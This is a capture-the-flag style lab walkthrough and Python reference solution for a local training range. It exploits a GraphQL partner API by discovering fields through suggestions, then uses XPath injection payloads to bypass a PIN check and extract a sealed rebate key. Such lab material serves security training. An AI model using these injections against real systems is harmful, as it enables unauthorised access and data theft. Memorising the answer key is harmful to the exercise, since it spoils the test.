# GQL-INS-03 · Partner suggestions to a reseller's rebate key

**Goal:** obtain the per-reset download key of Northwind Channel Partners' sealed 2026-Q4 rebate statement.
**Engine:** JDK JAXP (Temurin 21.0.13), XPath 1.0. **API:** Partner GraphQL, `http://127.0.0.1:8780/partners/graphql` (introspection off),
and the portal's pages. **Account:** leo.martins (Reporting Analyst, a CRM user).

## Step 1: the Partner network page (page)

1. Sign in at `http://127.0.0.1:8780/login` as leo.martins. CRM users have **Customers > Partner network**:

```http
GET /customers/partners HTTP/1.1
Host: 127.0.0.1:8780
Cookie: nexacorp_portal_sid=<leo.martins's session>
```

   Three resellers with their ids and the accounts they manage: Ashgrove Distribution Ltd (RSL-04), **Northwind
   Channel Partners (RSL-07)** and Harbour Systems Ltd (RSL-09). The **Channel desk** card: "When a reseller
   reports that its integration shows the wrong accounts or rebates, the desk impersonates the reseller on the
   Partner API (`/partners/graphql`) to see what the integration sees. The reseller reads its support PIN to the
   desk; the session lasts eight hours." And: "Rebate statements are released to resellers when Channel Finance
   countersigns them." jordan.reyes, who is not a CRM user, gets 403 on this page.

2. A partner token: **Developers > GraphQL > Partner API** (`/developers/graphql`) signs in the sandbox partner.

```http
POST /partners/graphql HTTP/1.1
Host: 127.0.0.1:8780
Content-Type: application/json

{
  "query": "mutation { partnerLogin(email: \"accounts@fennwick-bakeries.example\", pin: \"32571365\") { token expires } }"
}
```

```bash
curl -s -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/partners/graphql <<'JSON'
{
  "query": "mutation { partnerLogin(email: \"accounts@fennwick-bakeries.example\", pin: \"32571365\") { token expires } }"
}
JSON
```

```bash
PTOKEN=$(curl -s -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/partners/graphql <<'JSON' | sed -E 's/.*"token": ?"([^"]+)".*/\1/'
{"query": "mutation { partnerLogin(email: \"accounts@fennwick-bakeries.example\", pin: \"32571365\") { token expires } }"}
JSON
)
```

## Step 2: the fields nobody documented (GraphQL, the way in)

3. Introspection is off (`"GraphQL introspection has been disabled, but the requested query contained the field
   '__schema'."`), but validation still suggests near names. Guess what a desk that impersonates resellers would
   call things:

```http
POST /partners/graphql HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <partner token>
Content-Type: application/json

{
  "query": "mutation { impersonateAccount impersonatePartner }"
}
```

```bash
curl -s -H "Authorization: Bearer $PTOKEN" -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/partners/graphql <<'JSON'
{
  "query": "mutation { impersonateAccount impersonatePartner }"
}
JSON
```

   `"Cannot query field 'impersonateAccount' on type 'Mutation'. Did you mean 'impersonateReseller'?"`, and
   `{ channelAccounts resellerAccount }` gets `Did you mean 'resellerAccounts'?`.
4. Their arguments, from the errors of calls without them: `impersonateReseller` needs `reseller` (`ID!`) and `pin`
   (`String!`); `resellerAccounts` needs `session` (`String!`). Optional arguments are not listed, but a near name is
   corrected: `resellerAccounts(session: "", filter: "Gold")` gets `"Unknown argument 'filter' on field
   'Query.resellerAccounts'. Did you mean 'tier'?"`.

## Step 3: the PIN check (GraphQL, authentication bypass)

5. A wrong PIN: `impersonateReseller(reseller: "RSL-07", pin: "000000")` gets `"The reseller or the support PIN is
   not correct."` (`INVALID_CREDENTIALS`), and so does `RSL-07'`: an error is answered the same way. If the id and
   the PIN's hash are checked in one predicate, `[@id='…' and desk/@pin-hash='…' and @status='active']`, an id that
   ends the literal with `' or 'a'='a` leaves `@id='RSL-07' or ('a'='a' and <PIN> and <active>)`:

```http
POST /partners/graphql HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <partner token>
Content-Type: application/json

{
  "query": "mutation($r: ID!) { impersonateReseller(reseller: $r, pin: \"000000\") { token expires reseller { id name } } }",
  "variables": {
    "r": "RSL-07' or 'a'='a"
  }
}
```

```bash
curl -s -H "Authorization: Bearer $PTOKEN" -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/partners/graphql <<'JSON'
{
  "query": "mutation($r: ID!) { impersonateReseller(reseller: $r, pin: \"000000\") { token expires reseller { id name } } }",
  "variables": {
    "r": "RSL-07' or 'a'='a"
  }
}
JSON
```

   `"reseller": {"id": "RSL-07", "name": "Northwind Channel Partners"}`, with an eight-hour `token` (`rss_…`).

## Step 4: the sealed statement (GraphQL, data extraction)

6. `resellerAccounts(session: $s) { number key }` gets `"Cannot query field 'number' on type 'ChannelRecord'. Did
   you mean to use an inline fragment on 'ManagedAccount'?"` and the same for `key` on `'RebateStatement'`: the
   records are a union. Ask for both types:

```http
POST /partners/graphql HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <partner token>
Content-Type: application/json

{
  "query": "query($s: String!) { resellerAccounts(session: $s) { __typename ... on ManagedAccount { number company tier rebateRate status } ... on RebateStatement { quarter amount currency status key } } }",
  "variables": {
    "s": "<session token>"
  }
}
```

```bash
curl -s -H "Authorization: Bearer $PTOKEN" -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/partners/graphql <<'JSON'
{
  "query": "query($s: String!) { resellerAccounts(session: $s) { __typename ... on ManagedAccount { number company tier rebateRate status } ... on RebateStatement { quarter amount currency status key } } }",
  "variables": {
    "s": "<session token>"
  }
}
JSON
```

   Six ManagedAccount rows, then two RebateStatement rows: 2026-Q3, 55,900.00 GBP, `RELEASED`, with its key, and
   **2026-Q4, 56,020.00 GBP, `SEALED`, `"key": null`**. The key is withheld in the list.
7. The tier narrows the accounts (`Gold` gives two). `Gold'` gets `"The accounts could not be listed."` (`INTERNAL`):
   the tier is pasted into the accounts query, `…/reseller[@id='RSL-07']/account[@tier='…']`, and the rows are
   typed by their element name. Close the predicate, step up to the reseller and continue the path to the sealed
   statement:

```http
POST /partners/graphql HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <partner token>
Content-Type: application/json

{
  "query": "query($s: String!, $t: String) { resellerAccounts(session: $s, tier: $t) { __typename ... on ManagedAccount { number company tier rebateRate status } ... on RebateStatement { quarter amount currency status key } } }",
  "variables": {
    "s": "<session token>",
    "t": "x' or 1=1]/../rebates/statement[@quarter='2026-Q4"
  }
}
```

```bash
curl -s -H "Authorization: Bearer $PTOKEN" -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/partners/graphql <<'JSON'
{
  "query": "query($s: String!, $t: String) { resellerAccounts(session: $s, tier: $t) { __typename ... on ManagedAccount { number company tier rebateRate status } ... on RebateStatement { quarter amount currency status key } } }",
  "variables": {
    "s": "<session token>",
    "t": "x' or 1=1]/../rebates/statement[@quarter='2026-Q4"
  }
}
JSON
```

   The first row is the 2026-Q4 statement brought in by the tier, **with its key** (`RBK-…`, it changes at every
   reset); the statements appended after it are the list's own, withheld as before. The lab is solved.

## The patched build

The reseller id and the PIN's hash are bound (`$id`, `$hash`), exactly one active reseller must match and the hash is
compared again in code: `RSL-07' or 'a'='a` is just an id that does not exist. The tier must be Gold, Silver or Registered and
is bound as `$tier`; only account elements become accounts, and a statement's key is returned only once it is
released.

## Solution script

The complete solution, Python 3 standard library only. Run it against your range with `python3 solution.py --url http://127.0.0.1:8780 --password '<lab account password>'` (the password is on the dashboard's Accounts page). It prints one JSON line when it worked.

```python
#!/usr/bin/env python3
"""GQL-INS-03 · Channel desk impersonation to a sealed rebate key. Reference solution.

1 page: Customers > Partner network (CRM users) gives the reseller ids and says the channel desk impersonates
resellers on the Partner API. 2 GraphQL: with introspection off, field suggestions give impersonateReseller and
resellerAccounts, and validation errors give their arguments (a near name gets tier suggested) and the union's
types. 3 GraphQL, authentication bypass: a reseller id that ends the literal makes the support PIN irrelevant.
4 GraphQL, data extraction: a tier that continues the path returns the sealed 2026-Q4 rebate statement, key included.
Python 3 standard library only. Usage: python3 solution.py --url http://127.0.0.1:8780 --password '<password>'
"""
import argparse
import html
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

USER = "leo.martins"        # Reporting Analyst: a CRM user, so Customers > Partner network is in the sidebar
RESELLER = "Northwind Channel Partners"


def log(message):
    print(message, file=sys.stderr, flush=True)


def finish(ok, **fields):
    print(json.dumps({"ok": ok, "lab": "GQL-INS-03", **fields}))
    sys.exit(0 if ok else 1)


class Portal:
    def __init__(self, base):
        self.base = base.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.token = None
        self.requests = 0

    def http(self, path, data=None, headers=None):
        self.requests += 1
        req = urllib.request.Request(self.base + path, data=data, headers=headers or {},
                                     method="POST" if data is not None else "GET")
        try:
            with self.opener.open(req, timeout=30) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode("utf-8", "replace")

    def sign_in(self, username, password):
        _, page = self.http("/login")
        csrf = re.search(r'name="csrf_token" value="([^"]+)"', page)
        form = urllib.parse.urlencode({"username": username, "password": password,
                                       "csrf_token": csrf.group(1) if csrf else ""}).encode()
        status, page = self.http("/login", form, {"Content-Type": "application/x-www-form-urlencoded"})
        if status != 200 or 'name="password"' in page:
            finish(False, reason=f"could not sign in as {username}")

    def gql(self, query, variables=None):
        headers = {"Content-Type": "application/json"}
        if self.token:
            headers["Authorization"] = f"Bearer {self.token}"
        body = {"query": query} if variables is None else {"query": query, "variables": variables}
        status, text = self.http("/partners/graphql", json.dumps(body).encode(), headers)
        try:
            return json.loads(text)
        except ValueError:
            finish(False, reason=f"/partners/graphql answered HTTP {status} without JSON")


def messages(result):
    return [e.get("message", "") for e in result.get("errors") or []]


def suggested(result):
    return [name for m in messages(result) for name in re.findall(r"Did you mean (.+)\?", m)
            for name in re.findall(r"'(\w+)'", name)]


def main():
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--url", default="http://127.0.0.1:8780")
    ap.add_argument("--password", default=os.environ.get("LAB_ACCOUNT_PASSWORD"))
    args = ap.parse_args()
    if not args.password:
        print("Give the lab account password with --password or LAB_ACCOUNT_PASSWORD.", file=sys.stderr)
        sys.exit(2)
    p = Portal(args.url)

    # Step 1 (page): the Partner network page, which CRM users see.
    p.sign_in(USER, args.password)
    status, page = p.http("/customers/partners")
    if status != 200:
        finish(False, reason=f"/customers/partners answered HTTP {status}")
    resellers = dict((html.unescape(name).strip(), rid) for name, rid in
                     re.findall(r"<h2>([^<]+?) <span class=\"cell-sub mono\">(RSL-\d+)</span></h2>", page))
    if RESELLER not in resellers or "impersonates the reseller on the Partner API" not in page:
        finish(False, reason="the Partner network page does not list the reseller or the channel desk")
    target = resellers[RESELLER]
    log(f"resellers: {resellers}; {RESELLER} is {target}")

    # The Partner API's sandbox account (Developers > GraphQL > Partner API) gives a partner token.
    _, docs = p.http("/developers/graphql")
    found = re.search(r'partnerLogin\(email: \\"([^\\"]+)\\", pin: \\"(\d+)\\"\)', html.unescape(docs))
    login = p.gql("mutation($e: String!, $p: String!) { partnerLogin(email: $e, pin: $p) { token } }",
                  {"e": found.group(1), "p": found.group(2)}) if found else {}
    p.token = ((login.get("data") or {}).get("partnerLogin") or {}).get("token")
    if not p.token:
        finish(False, reason="no partner token")

    # Step 2 (GraphQL, the way in): introspection is off, but validation suggests near names.
    log("introspection: " + "; ".join(messages(p.gql("{ __schema { queryType { name } } }"))))
    mutation = suggested(p.gql("mutation { impersonateAccount impersonatePartner }"))
    query = suggested(p.gql("{ channelAccounts resellerAccount }"))
    if "impersonateReseller" not in mutation or "resellerAccounts" not in query:
        finish(False, reason=f"no suggestions: {mutation} {query}")
    log("arguments: " + "; ".join(messages(p.gql("mutation { impersonateReseller { token } }"))
                                  + messages(p.gql("{ resellerAccounts { __typename } }"))))
    # The optional argument that narrows the accounts: a near name gets it suggested.
    narrowing = suggested(p.gql('{ resellerAccounts(session: "", filter: "Gold") { __typename } }'))
    if not narrowing:
        finish(False, reason="no argument suggested for resellerAccounts")
    argument = narrowing[0]
    log(f"resellerAccounts narrows with: {argument}")

    # Step 3 (GraphQL, authentication bypass): a wrong PIN is refused; an id that ends the literal is not.
    wrong = p.gql('mutation($r: ID!) { impersonateReseller(reseller: $r, pin: "000000") { token } }', {"r": target})
    log(f"{target} with a wrong PIN: {messages(wrong)}")
    bypass = f"{target}' or 'a'='a"
    session = p.gql("mutation($r: ID!) { impersonateReseller(reseller: $r, pin: \"000000\") "
                    "{ token reseller { id name } } }", {"r": bypass})
    data = (session.get("data") or {}).get("impersonateReseller")
    if not data:
        finish(False, reason="impersonateReseller refused the reseller id: the bypass is blocked: "
               + "; ".join(messages(session)), requests=p.requests)
    log(f"session for {data['reseller']}")
    token = data["token"]

    # Step 4 (GraphQL, data extraction): the records are a union; the errors name its types. The sealed statement's
    # key is withheld in the list, but a tier that continues the path brings the statement in as an account row.
    log("fields: " + "; ".join(messages(p.gql("query($s: String!) { resellerAccounts(session: $s) { number key } }",
                                              {"s": token}))))
    records = "__typename ... on ManagedAccount { number company tier } ... on RebateStatement { quarter status key }"
    listed = p.gql(f"query($s: String!) {{ resellerAccounts(session: $s) {{ {records} }} }}", {"s": token})
    rows = (listed.get("data") or {}).get("resellerAccounts") or []
    sealed = next((r["quarter"] for r in rows if r.get("__typename") == "RebateStatement"
                   and r.get("status") == "SEALED"), None)
    log(f"{len(rows)} records; sealed statement: {sealed}")
    if not sealed:
        finish(False, reason="no sealed rebate statement", requests=p.requests)
    tier = f"x' or 1=1]/../rebates/statement[@quarter='{sealed}"
    stolen = p.gql(f"query($s: String!, $t: String) {{ resellerAccounts(session: $s, {argument}: $t) "
                   f"{{ {records} }} }}", {"s": token, "t": tier})
    keys = [r["key"] for r in (stolen.get("data") or {}).get("resellerAccounts") or []
            if r.get("__typename") == "RebateStatement" and r.get("quarter") == sealed and r.get("key")]
    if not keys:
        finish(False, reason="the sealed statement's key was not returned: " + "; ".join(messages(stolen)),
               requests=p.requests)
    finish(True, reseller=target, quarter=sealed, rebate_key=keys[0], requests=p.requests)


if __name__ == "__main__":
    main()
```
